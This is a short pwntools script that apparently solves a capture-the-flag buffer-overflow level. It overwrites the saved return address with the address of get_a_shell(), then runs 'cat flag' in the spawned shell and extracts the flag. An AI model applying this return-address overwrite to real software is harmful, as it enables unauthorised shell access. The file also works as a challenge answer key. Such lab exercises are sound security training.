#!/usr/bin/env python

import re
from pwn import *

e = ELF('./bof-level11')
p = e.process()


# exploit the program!

# First fill the buffer exactly up to the saved
# return address (28 bytes of padding).
# Then overwrite the return address with the address of get_a_shell().
# When the function returns, execution jumps directly to get_a_shell().

padding = b"A" * 28

# target = p32(0x08048550)
addr_get_a_shell = p32(e.symbols['get_a_shell'])

payload = padding + addr_get_a_shell

p.sendline(payload)

# get the flag
# p.interactive()

sleep(0.5)
p.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', p.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
